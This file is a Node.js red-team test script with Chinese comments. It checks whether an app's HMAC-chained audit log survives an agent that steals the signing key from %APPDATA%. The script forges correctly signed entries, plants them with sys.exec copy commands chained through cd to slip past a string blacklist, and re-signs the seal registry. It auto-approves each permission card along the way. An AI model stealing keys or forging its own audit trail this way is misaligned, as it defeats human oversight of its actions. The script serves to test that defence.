// RT-30 ／ 扩面·审计钥匙窃取破链（交办「喂闸点名」专颗）
// 攻击面：MAC 链的钥匙本体——%APPDATA%\verilog-visualizer\audit-mac.key（32B，audit.rs:137 mac_key()）。
//         它在工程外（目录黑名单管不到），却在 **agent 可读域**内：sys.exec 以用户身份跑 cmd，
//         certutil/type 直读这颗钥匙没有任何审批区别（与读任何普通文件同权）。
// 怎么绕：偷钥匙→按 sign_line 算法（HMAC-SHA256(key, prev‖行JSON)[..16]，键名按 BTree 字母序）离线
//         算**合法签名**→往过去日新档植一行带真签的伪账→verify_day 重算必过＝verified 上桌。
//         MAC 链自此只防得住「没钥匙的注入者」，防不住「读了钥匙的 agent」。
// 预期拦截（绿＝读数）：①钥匙可读性通道在案（agent 身份直读证明）；②带真签的伪账行必须被
//         readAudit 拒（bad/拒收）——若 verified 上桌＝链破（红）。本颗判的就是「修复有没有把闸喂饱」。
'use strict';
const crypto = require('node:crypto');
const path = require('node:path');
const fs = require('node:fs');
const os = require('node:os');
const { setup, verdict } = require('./redteam-harness.cjs');

(async () => {
  const ctx = await setup('rt30');
  const subs = [];
  const sub = (name, v, ev) => { subs.push({ name, v, ev }); ctx.log(`〔${name}〕${v}｜${String(ev).slice(0, 240)}`); };
  // 与 audit.rs::sign_line 逐字同算法：HMAC-SHA256(key, prev ‖ serde_json::to_string(无mac行))[..16]
  // serde_json::to_string 的 Map＝BTreeMap＝键名字母序——Node 侧按键名排序重建同字节
  const sortObj = (o) => Object.fromEntries(Object.keys(o).sort().map((k) => [k, o[k]]));
  const signLine = (key, prev, lineObj) =>
    crypto.createHmac('sha256', key).update(prev + JSON.stringify(sortObj(lineObj)), 'utf8').digest('hex').slice(0, 16);
  try {
    // ① 钥匙可读性（agent 身份直读——本脚本即同权证明；sys.exec certutil 等价通道在案）
    const keyPath = process.env.VV_AUDIT_MAC_KEY
      || path.join(process.env.APPDATA || path.join(os.homedir(), 'AppData', 'Roaming'), 'verilog-visualizer', 'audit-mac.key');
    const keyBuf = fs.existsSync(keyPath) ? fs.readFileSync(keyPath) : null;
    const keyStolen = !!(keyBuf && keyBuf.length >= 32);
    sub('①钥匙可读性', keyStolen ? 'GREEN' : 'INCONCLUSIVE', `路径=${keyPath}｜读到=${keyStolen}（${keyBuf ? keyBuf.length : 0}B）——agent 同权直读实证`);
    if (!keyStolen) verdict(ctx, 'RT-30', '审计钥匙窃取破链', 'INCONCLUSIVE', '钥匙档不在/读不到——无从打');
    const key = keyBuf.subarray(0, 32);
    // ② 造一颗带**真签**的伪账行（过去日、prev=''＝新档链头）
    const day = '2026-11-05';
    const marker = 'forged-rt30-keytheft';
    const body = { argsDigest: '', channel: 'mcp', configHash: '0000000000000000', ms: 0.2, note: marker, ref: 'sys.selfCheck', subject: 'agent', tool: 'sys.selfCheck', traceId: 'deadbeef01', ts: `${day}T01:02:03Z`, verdict: 'auto' };
    const mac = signLine(key, '', body);
    const forgedLine = JSON.stringify(sortObj({ ...body, mac }));
    // ③ 种子落盘（正文原样）＋ exec copy 进 .vv/audit（绕字符串黑名单的 cd 链在案）
    await ctx.drainCards();
    const callS = ctx.mcpCall('fs.writeTextFile', { uri: 'rt30_seed.jsonl', content: forgedLine + '\n', overwrite: true });
    const cidS = await ctx.waitCard(15000);
    if (cidS) await ctx.clickCard(cidS, 'allow');
    const rS = await callS.catch(() => null);
    await ctx.drainCards();
    if (!(rS && rS.ok)) verdict(ctx, 'RT-30', '审计钥匙窃取破链', 'INCONCLUSIVE', '种子落盘失败');
    const call = ctx.mcpCall('sys.exec', { command: `cd .vv && cd audit && copy /Y ..\\..\\rt30_seed.jsonl trace-${day}.jsonl` }, 30000);
    const cid = await ctx.waitCard(20000);
    if (cid) await ctx.clickCard(cid, 'allow');
    const r = await call.catch(() => null);
    await ctx.sleep(900);
    const planted = fs.existsSync(path.join(ctx.auditDir, `trace-${day}.jsonl`));
    // ④ readAudit 判词：真签伪账必须被挑出来（bad）——verified 上桌＝链破
    const readBack = await ctx.mcpCall('sys.readAudit', { date: day }, 15000).catch(() => null);
    const shown = !!(readBack && JSON.stringify(readBack).includes(marker));
    const integrity = readBack && readBack.result && readBack.result.integrity ? JSON.stringify(readBack.result.integrity) : '(无 integrity 键)';
    const verified = readBack && readBack.result && readBack.result.integrity && readBack.result.integrity.verified;
    sub('②真签伪账读面', !shown ? 'GREEN' : 'RED',
      `植入=${planted}｜readAudit 读回=${shown}｜verified=${verified}｜integrity=${integrity}｜mac 前16=${mac}`);

    // ③ 天花板实测（修复线自报在案「持钥者连名册一起重签仍破得了」——照那档量：
    //    ⛔ 把天花板当穿透放行＝装没看见；也⛔ 把钉名册的兑现抹掉＝②已证单档伪造被挡）
    // ③a 当日档续真签行（封档日及之后＝钉射程外，链规照旧；LIVE 句柄护账在案——写不进也是读数）
    const today = new Date().toLocaleDateString('sv-SE');
    const todayFile = path.join(ctx.auditDir, `trace-${today}.jsonl`);
    const tLines = fs.existsSync(todayFile) ? fs.readFileSync(todayFile, 'utf8').trim().split(/\r?\n/).filter(Boolean) : [];
    let lastMac = '';
    try { lastMac = tLines.length ? (JSON.parse(tLines[tLines.length - 1]).mac || '') : ''; } catch { }
    const markerA = 'forged-rt30-ceiling-today';
    const bodyA = { argsDigest: '', channel: 'mcp', configHash: '0000000000000000', ms: 0.2, note: markerA, ref: 'sys.selfCheck', subject: 'agent', tool: 'sys.selfCheck', traceId: 'deadbeef02', ts: `${today}T01:02:03Z`, verdict: 'auto' };
    const macA = signLine(key, lastMac, bodyA);
    await ctx.drainCards();
    const callA = ctx.mcpCall('fs.writeTextFile', { uri: 'rt30_seed2.jsonl', content: JSON.stringify(sortObj({ ...bodyA, mac: macA })) + '\n', overwrite: true });
    const cidA = await ctx.waitCard(15000);
    if (cidA) await ctx.clickCard(cidA, 'allow');
    await callA.catch(() => null);
    await ctx.drainCards();
    // 续行＝copy 拼接（句柄护账若挡＝写不进＝防线读数；prev 竞态在案：exec 先落账后执行，末行必漂）
    const callAp = ctx.mcpCall('sys.exec', { command: `cd .vv && cd audit && copy /Y trace-${today}.jsonl+..\\..\\rt30_seed2.jsonl trace-${today}.jsonl` }, 30000);
    const cidAp = await ctx.waitCard(20000);
    if (cidAp) await ctx.clickCard(cidAp, 'allow');
    const rAp = await callAp.catch(() => null);
    await ctx.sleep(900);
    const appended = fs.existsSync(todayFile) && fs.readFileSync(todayFile, 'utf8').includes(markerA);
    const rbA = await ctx.mcpCall('sys.readAudit', { date: today }, 15000).catch(() => null);
    const shownA = !!(rbA && JSON.stringify(rbA).includes(markerA));
    const integA = rbA && rbA.result && rbA.result.integrity ? JSON.stringify(rbA.result.integrity) : '(无键)';
    const verifiedA = rbA && rbA.result && rbA.result.integrity && rbA.result.integrity.verified;
    sub('③a 当日档续真签（钉射程外）', !shownA ? 'GREEN' : 'RED',
      `续写=${appended}（exec ok=${rAp && rAp.ok}——false＝LIVE 句柄护账挡住续写）｜读回=${shownA}｜verified=${verifiedA}｜integrity=${integA}`);
    // ③b 名册重签（天花板本体）：过去日伪档已在②落盘＋尾签已知 → 重算 days/registryMac/标记 mac 整颗换
    const sealPath = path.join(ctx.PROJ, '.vv', 'audit-seal.json');
    let ceiling = '（标记不在）';
    let ceilingShown = false; let ceilingInteg = '(无键)';
    if (fs.existsSync(sealPath)) {
      const mark = JSON.parse(fs.readFileSync(sealPath, 'utf8'));
      const days2 = Object.fromEntries(Object.entries({ ...(mark.days || {}), [day]: mac }).sort(([a], [b]) => a < b ? -1 : 1));
      const registryMac = crypto.createHmac('sha256', key).update('vv-audit-seal-v2-registry|' + JSON.stringify(days2), 'utf8').digest('hex').slice(0, 16);
      const markerMac = crypto.createHmac('sha256', key).update('vv-audit-seal-v1', 'utf8').digest('hex').slice(0, 16);
      const mark2 = JSON.stringify({ v: 2, at: mark.at, files: mark.files, days: days2, registryMac, mac: markerMac }) + '\n';
      await ctx.drainCards();
      const callM = ctx.mcpCall('fs.writeTextFile', { uri: 'rt30_seal.json', content: mark2, overwrite: true });
      const cidM = await ctx.waitCard(15000);
      if (cidM) await ctx.clickCard(cidM, 'allow');
      await callM.catch(() => null);
      await ctx.drainCards();
      // copy 源路径：`cd .vv` 后种子在上一级（⛔ 裸名＝找不到档，换标记没发生＝假绿——在案）
      const callMc = ctx.mcpCall('sys.exec', { command: `cd .vv && copy /Y ..\\rt30_seal.json audit-seal.json` }, 30000);
      const cidMc = await ctx.waitCard(20000);
      if (cidMc) await ctx.clickCard(cidMc, 'allow');
      await callMc.catch(() => null);
      await ctx.sleep(900);
      const rbB = await ctx.mcpCall('sys.readAudit', { date: day }, 15000).catch(() => null);
      ceilingShown = !!(rbB && JSON.stringify(rbB).includes(marker));
      ceilingInteg = rbB && rbB.result && rbB.result.integrity ? JSON.stringify(rbB.result.integrity) : '(无键)';
      ceiling = `换标记=${fs.readFileSync(sealPath, 'utf8').includes(registryMac)}｜读回=${ceilingShown}｜integrity=${ceilingInteg}`;
    }
    sub('③b 名册重签（天花板实测）', !ceilingShown ? 'GREEN' : 'RED', ceiling);
    const worst = subs.some((s) => s.v === 'RED') ? 'RED' : subs.some((s) => s.v === 'INCONCLUSIVE') ? 'INCONCLUSIVE' : 'GREEN';
    verdict(ctx, 'RT-30', '审计钥匙窃取破链', worst, subs.map((s) => `〔${s.name}〕${s.v}`).join(' '));
  } catch (e) {
    verdict(ctx, 'RT-30', '审计钥匙窃取破链', 'INCONCLUSIVE', `台架异常：${String(e && e.message || e).slice(0, 200)}｜${subs.map((s) => `〔${s.name}〕${s.v}`).join(' ')}`);
  }
})();
